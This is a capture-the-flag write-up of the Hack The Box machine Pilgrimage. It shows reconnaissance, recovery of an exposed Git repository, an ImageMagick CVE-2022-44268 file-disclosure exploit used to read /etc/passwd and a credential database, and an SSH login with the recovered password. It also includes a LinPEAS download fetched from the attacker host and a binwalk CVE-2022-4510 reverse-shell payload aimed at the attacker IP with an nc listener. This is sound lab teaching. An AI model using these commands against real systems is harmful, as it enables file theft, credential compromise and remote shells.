# **Hack The Box – Pilgrimage Write-up**
![](images/1.png)
**Target:** Pilgrimage  
**Platform:** Hack The Box  
**Operating System:** Linux  
**Attacker IP:** `10.10.14.25`  
**Target IP:** `10.10.11.230`  
**Initial Access:** ImageMagick file disclosure (CVE-2022-44268)  
**Privilege Escalation:** Binwalk path traversal / RCE (CVE-2022-4510)

_The IP addresses below are examples. Replace them with the current IP addresses assigned to your HTB VPN connection and target machine._

## **1. Reconnaissance**

I started by performing a full TCP port scan against the target to identify the services exposed on the machine.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ sudo nmap -sS -Pn --max-retries 1 --min-rate 20 -p- 10.10.11.230
```

The scan identified two accessible ports:

|Port|State|Service|
|---|---|---|
|22|Open|SSH|
|80|Open|HTTP|

With only SSH and HTTP exposed, I moved on to service and version detection.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ sudo nmap -sS -Pn -sV -sC -p 22,80 pilgrimage.htb
```

The results provided the following information:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1
80/tcp open  http    nginx 1.18.0

|_http-title: Pilgrimage - Shrink Your Images
| http-git:
|   10.10.11.230:80/.git/
|     Git repository found!
|     Last commit message: Pilgrimage image shrinking service initial commit.
```

One finding immediately caught my attention: the web server was exposing a `.git` repository.

I also ran Nmap's vulnerability scripts to check for additional issues.

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ sudo nmap -sS -Pn --script vuln -p 22,80 pilgrimage.htb
```

Although the scan did not report a direct exploitable vulnerability, it confirmed the presence of the exposed Git directory and identified several PHP application endpoints.

## **2. Recovering the Website Source Code**

When I tried browsing to:

```
http://pilgrimage.htb/.git/
```

the server returned a `403 Forbidden` response.

This meant that directory listing was restricted. However, the individual Git metadata files could still be accessible if their paths were known.

Rather than manually requesting each file, I used **git-dumper**, a Python utility that reconstructs Git repositories exposed through web servers.

First, I installed it:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ python -m pip install git-dumper
```

Then I ran it against the target website:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ git-dumper http://pilgrimage.htb source
```

The tool retrieved the accessible Git objects and metadata, then reconstructed the repository.

After the process completed, I inspected the recovered files:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ cd source

┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage/source]
└─$ ls -lah
```

Among the recovered files were:

```
assets/
dashboard.php
index.php
login.php
logout.php
magick
register.php
vendor/
```

The most interesting discovery was the `magick` executable. It appeared to be a bundled ImageMagick binary used by the application to process uploaded images.

I checked its version:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage/source]
└─$ ./magick --version
```

The output showed:

```
Version: ImageMagick 7.1.0-49 beta Q16-HDRI x86_64
```

This version led me to investigate a known ImageMagick vulnerability.

## **3. Exploiting ImageMagick – CVE-2022-44268**

The vulnerability I found was **CVE-2022-44268**, an information disclosure issue affecting certain ImageMagick versions.

The flaw involves specially crafted PNG images. When ImageMagick processes such an image, it can read a file from the server and embed its contents into the resulting image.

If the ImageMagick process has permission to access the requested file, an attacker may be able to recover its contents.

This was particularly interesting because the Pilgrimage website allowed users to upload images for processing.

I used a publicly available Python exploit to generate a PNG file designed to read `/etc/passwd`.

The command was:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ python CVE-2022-44268.py \
    --image owl.png \
    --file-to-read /etc/passwd \
    --output evil_owl.png
```

I then logged in to the website and uploaded `evil_owl.png` through the image upload functionality on the dashboard.

After processing the image, the application returned a URL similar to:

```
http://pilgrimage.htb/shrunk/650adc2f4407b.png
```

The generated image contained the data read by ImageMagick. I used the exploit's extraction functionality to retrieve it:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ python CVE-2022-44268.py \
    --url http://pilgrimage.htb/shrunk/650adc2f4407b.png
```

The recovered file contained the server's `/etc/passwd` entries.

One particularly useful entry was:

```
emily:x:1000:1000:emily,,,:/home/emily:/bin/bash
```

This revealed a local user named `emily`.

At this point, I had identified a valid username, but I still needed to obtain her credentials.

## **4. Extracting the Application Database**

I initially considered brute-forcing Emily's SSH password, but that approach did not produce useful results.

Since I already had the website's source code, I decided to inspect the authentication implementation instead.

While reviewing `login.php`, I found the following database connection:

```
$db = new PDO('sqlite:/var/db/pilgrimage');

$stmt = $db->prepare(
    "SELECT * FROM users WHERE username = ? and password = ?"
);

$stmt->execute(array($username, $password));
```

This revealed that the application stored its user information in a SQLite database located at:

```
/var/db/pilgrimage
```

The earlier ImageMagick vulnerability could potentially be used to read this database as well.

I created another specially crafted PNG, this time targeting the SQLite database file, and uploaded it through the website.

After downloading the resulting image, I used the extraction script to recover the database contents.

During this process, I encountered a Python decoding issue because some extracted bytes were not valid UTF-8 characters.

To work around it, I modified the decoding operation in the exploit script.

Original:

```
decrypted_profile_type = bytes.fromhex(    raw_profile_type_stipped).decode('utf-8')
```

Modified:

```
decrypted_profile_type = bytes.fromhex(    raw_profile_type_stipped).decode('utf-8', errors='ignore')
```

This allowed Python to ignore invalid byte sequences and display the remaining readable data.

The extracted output was not a clean SQLite dump, but it contained useful information. In particular, I found a username and a password-like string:

```
emily
abigchonkyboi123
```

Since the database was associated with the website's authentication system and the username matched the local account discovered earlier, I tested these credentials against SSH.

## **5. Getting SSH Access as Emily**

I connected to the target using the recovered credentials:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ ssh emily@10.10.11.230
```

After entering the password, the login succeeded.

```
Linux pilgrimage 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1

Last login: Wed Sep 20 22:26:46 2023

emily@pilgrimage:~$
```

I now had an interactive shell as the local user `emily`.

## **6. Local Enumeration**

With initial access established, I began checking the system for potential privilege escalation paths.

I used LinPEAS to automate much of the local enumeration.

From my attacker machine, I hosted the script using a simple HTTP server:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ python3 -m http.server 8000
```

On the target machine, I downloaded and executed it:

```
emily@pilgrimage:~$ wget http://10.10.14.25:8000/linpeas.sh

emily@pilgrimage:~$ chmod +x linpeas.sh

emily@pilgrimage:~$ ./linpeas.sh
```

During the enumeration, I found an interesting script:

```
/usr/sbin/malwarescan.sh
```

I inspected its contents:

```
emily@pilgrimage:~$ cat /usr/sbin/malwarescan.sh
```

The script contained:

```
#!/bin/bash

blacklist=("Executable script" "Microsoft executable")

/usr/bin/inotifywait -m -e create /var/www/pilgrimage.htb/shrunk/ | while read FILE; do
        filename="/var/www/pilgrimage.htb/shrunk/$(/usr/bin/echo "$FILE" | /usr/bin/tail -n 1 | /usr/bin/sed -n -e 's/^.*CREATE //p')"
        binout="$(/usr/local/bin/binwalk -e "$filename")"

        for banned in "${blacklist[@]}"; do
                if [[ "$binout" == *"$banned"* ]]; then
                        /usr/bin/rm "$filename"
                        break
                fi
        done
done
```

The script monitors the website's image upload directory:

```
/var/www/pilgrimage.htb/shrunk/
```

Whenever a new file is created, it runs `binwalk` against that file with extraction enabled.

It then checks the output for certain file types and deletes files matching its blacklist.

I also used `top` to inspect running processes and noticed that the malware scanning script was running with root privileges.

This was an important discovery: if I could exploit the `binwalk` command executed by this root-owned process, I might be able to escalate my privileges.

## **7. Binwalk Vulnerability – CVE-2022-4510**

I checked the version of Binwalk installed on the machine and researched whether it had any known vulnerabilities.

The relevant issue was **CVE-2022-4510**, a path traversal vulnerability affecting Binwalk versions from 2.1.2b through 2.3.3.

The vulnerability is related to the PFS filesystem extractor.

When Binwalk processes a specially crafted PFS filesystem in extraction mode, it may write files to arbitrary locations. This can be abused to place a malicious Binwalk plugin in the user's plugin directory.

Since the vulnerable script executes Binwalk as root, exploiting this behaviour could potentially lead to privilege escalation.

The important part of the vulnerable script was:

```
binout="$(/usr/local/bin/binwalk -e "$filename")"
```

The `-e` option instructs Binwalk to extract files from the supplied input.

Because the script automatically processes newly uploaded files, the image upload functionality provided a way to trigger the vulnerable extraction process.

## **8. Preparing the Binwalk Exploit**

I searched for a proof-of-concept targeting CVE-2022-4510 and found an exploit that could generate a malicious image containing a crafted filesystem structure.

The exploit could be configured to establish a reverse connection to my attacker machine.

I prepared a listener on my machine:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ nc -lvnp 4444
```

Then I generated the malicious image using the exploit:

```
┌──(iamwhoiam㉿stp369)-[~/HTB/Pilgrimage]
└─$ python3 walkingpath.py reverse input.png 10.10.14.25 4444
```

The generated image was intended to trigger the vulnerable Binwalk extraction process when uploaded to the application.

![](images/2.png)
**Note:** The supplied walkthrough ends at the exploit-generation command. It does not include the subsequent upload procedure, reverse-shell output, or confirmation of root access, so I have not added those results as if they were verified.

## **Key Findings**

| Stage                              | Finding                                                   |
| ---------------------------------- | --------------------------------------------------------- |
| Reconnaissance                     | SSH and HTTP exposed                                      |
| Web enumeration                    | Publicly accessible Git repository                        |
| Source code analysis               | Discovered bundled ImageMagick binary                     |
| Initial vulnerability              | CVE-2022-44268 – ImageMagick information disclosure       |
| Credential discovery               | SQLite database exposed through the image-processing flaw |
| Initial access                     | SSH login as `emily`                                      |
| Privilege escalation discovery     | Root-owned malware scanning script                        |
| Privilege escalation vulnerability | CVE-2022-4510 – Binwalk path traversal                    |

## **Lessons Learned**

1. **Exposed Git repositories can reveal application internals.** Even when directory listing is disabled, Git metadata may still be downloadable.
    
2. **Image-processing tools can introduce serious security risks.** An outdated ImageMagick version allowed sensitive files to be disclosed through crafted PNG images.
    
3. **Application databases should never be accessible to untrusted processes.** The SQLite database contained credentials that enabled SSH access.
    
4. **Automated root-owned scripts require careful security review.** The malware scanning script trusted uploaded files and passed them to a vulnerable extraction utility.
    
5. **Software version checks are valuable during privilege escalation.** Identifying the Binwalk version helped uncover a potential path to higher privileges.
